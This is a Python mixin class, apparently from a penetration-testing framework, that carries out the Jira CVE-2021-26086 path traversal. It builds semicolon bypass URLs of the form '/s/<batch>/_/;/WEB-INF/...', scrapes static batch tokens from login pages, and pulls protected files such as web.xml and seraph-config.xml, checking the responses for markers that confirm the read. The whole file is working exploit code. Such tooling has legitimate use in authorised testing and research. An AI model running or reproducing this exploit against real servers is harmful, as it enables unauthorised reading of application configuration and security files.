#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Atlassian Jira web application HTTP mixin."""

from __future__ import annotations

import re
from typing import Iterable

from lib.protocols.http.http_client import Http_client


class Jira(Http_client):
    """
    Jira webapp helpers (static batch URLs, semicolon bypass paths).

    Example::

        class Module(Auxiliary, Jira):
            def run(self):
                ok, batch, status, body = self.jira_read_cve_2021_26086_file("WEB-INF/web.xml")
    """

    STATIC_BATCH_RE = re.compile(r"/s/([a-zA-Z0-9_-]+)/_/", re.IGNORECASE)
    DEFAULT_STATIC_BATCH = "cfx"

    CVE_2021_26086_READ_PATHS: tuple[tuple[str, bytes], ...] = (
        ("WEB-INF/web.xml", b"<web-app"),
        ("WEB-INF/decorators.xml", b"<decorators"),
        ("WEB-INF/classes/seraph-config.xml", b"<security-config"),
        (
            "META-INF/maven/com.atlassian.jira/jira-webapp-dist/pom.properties",
            b"groupId=com.atlassian.jira",
        ),
        (
            "META-INF/maven/com.atlassian.jira/jira-webapp-dist/pom.xml",
            b"<project",
        ),
        (
            "META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.xml",
            b"<project",
        ),
        (
            "META-INF/maven/com.atlassian.jira/atlassian-jira-webapp/pom.properties",
            b"groupId=com.atlassian.jira",
        ),
    )

    def jira_base_path(self) -> str:
        return (self.path or "/").rstrip("/")

    @classmethod
    def jira_semicolon_bypass_path(cls, base: str, batch: str, webapp_relative: str) -> str:
        batch_token = batch.strip().strip("/")
        target = webapp_relative.lstrip("/")
        prefix = (base or "").rstrip("/")
        suffix = f"/s/{batch_token}/_/;/{target}"
        return f"{prefix}{suffix}" if prefix else suffix

    def jira_discover_static_batches(self, base: str | None = None) -> list[str]:
        root = self.jira_base_path() if base is None else (base or "").rstrip("/")
        found: list[str] = []
        seen: set[str] = set()
        paths = (f"{root}/login.jsp", f"{root}/", "/login.jsp", "/")
        for path in paths:
            r = self.http_request("GET", path, allow_redirects=True)
            if not r or int(r.status_code or 0) not in (200, 302):
                continue
            for match in self.STATIC_BATCH_RE.finditer(r.text or ""):
                token = match.group(1)
                if token not in seen:
                    seen.add(token)
                    found.append(token)
        return found

    def jira_static_batch_candidates(
        self,
        *,
        prefer: str | None = None,
        discover_html: bool = True,
        fallback: str | None = None,
    ) -> list[str]:
        seen: set[str] = set()
        ordered: list[str] = []

        def add(token: str | None) -> None:
            if not token:
                return
            key = token.strip().strip("/")
            if not key or key in seen:
                return
            seen.add(key)
            ordered.append(key)

        add(prefer)
        if discover_html:
            for token in self.jira_discover_static_batches():
                add(token)
        add(fallback or self.DEFAULT_STATIC_BATCH)
        return ordered or [self.DEFAULT_STATIC_BATCH]

    def jira_resolve_cve_2021_26086_target(self, target: str) -> tuple[str, bytes]:
        cleaned = target.strip().lstrip("/")
        for path, marker in self.CVE_2021_26086_READ_PATHS:
            if path == cleaned or path.endswith(cleaned):
                return path, marker
        for path, marker in self.CVE_2021_26086_READ_PATHS:
            if cleaned.endswith(path.split("/")[-1]):
                return path, marker
        return "WEB-INF/web.xml", b"<web-app"

    @classmethod
    def jira_webapp_file_marker(cls, target: str) -> bytes | None:
        cleaned = target.strip().lstrip("/")
        for path, marker in cls.CVE_2021_26086_READ_PATHS:
            if path == cleaned or path.endswith(cleaned):
                return marker
        return None

    @classmethod
    def jira_body_matches_marker(cls, body: bytes, marker: bytes, target: str) -> bool:
        if not body or marker not in body:
            return False
        if target.endswith("pom.xml") and b"atlassian" not in body.lower():
            return False
        return True

    def jira_fetch_cve_2021_26086_file(
        self,
        batch: str,
        webapp_relative: str,
        base: str | None = None,
    ) -> tuple[int, bytes]:
        root = self.jira_base_path() if base is None else (base or "").rstrip("/")
        path = self.jira_semicolon_bypass_path(root, batch, webapp_relative)
        r = self.http_request("GET", path, allow_redirects=False)
        if not r:
            return 0, b""
        return int(r.status_code or 0), r.content or b""

    def jira_read_cve_2021_26086_file(
        self,
        target: str,
        *,
        batches: Iterable[str] | None = None,
        try_all_batches: bool = True,
        base: str | None = None,
    ) -> tuple[bool, str, int, bytes]:
        resolved, marker = self.jira_resolve_cve_2021_26086_target(target)
        token_list = list(batches) if batches is not None else [self.DEFAULT_STATIC_BATCH]
        if not token_list:
            token_list = [self.DEFAULT_STATIC_BATCH]
        if not try_all_batches:
            token_list = token_list[:1]

        last_status = 0
        for batch in token_list:
            status, body = self.jira_fetch_cve_2021_26086_file(batch, resolved, base)
            last_status = status
            if status != 200:
                continue
            if self.jira_body_matches_marker(body, marker, resolved):
                return True, batch, status, body
        first = token_list[0] if token_list else self.DEFAULT_STATIC_BATCH
        return False, first, last_status, b""

    def jira_probe_cve_2021_26086(
        self,
        target: str,
        *,
        batches: Iterable[str] | None = None,
        base: str | None = None,
    ) -> tuple[str, str, bytes] | None:
        """Return ``(batch, webapp_path, body)`` for *target* or a known fallback file."""
        cleaned = target.strip().lstrip("/")
        path_resolved, _marker = self.jira_resolve_cve_2021_26086_target(cleaned)
        token_list = list(batches) if batches is not None else self.jira_static_batch_candidates()

        ok, batch, _status, body = self.jira_read_cve_2021_26086_file(
            cleaned,
            batches=token_list,
            try_all_batches=True,
            base=base,
        )
        if ok:
            return batch, path_resolved, body

        for fallback, fb_marker in self.CVE_2021_26086_READ_PATHS:
            if fallback == path_resolved:
                continue
            for batch_token in token_list:
                status, fb_body = self.jira_fetch_cve_2021_26086_file(
                    batch_token, fallback, base
                )
                if status == 200 and self.jira_body_matches_marker(fb_body, fb_marker, fallback):
                    return batch_token, fallback, fb_body
        return None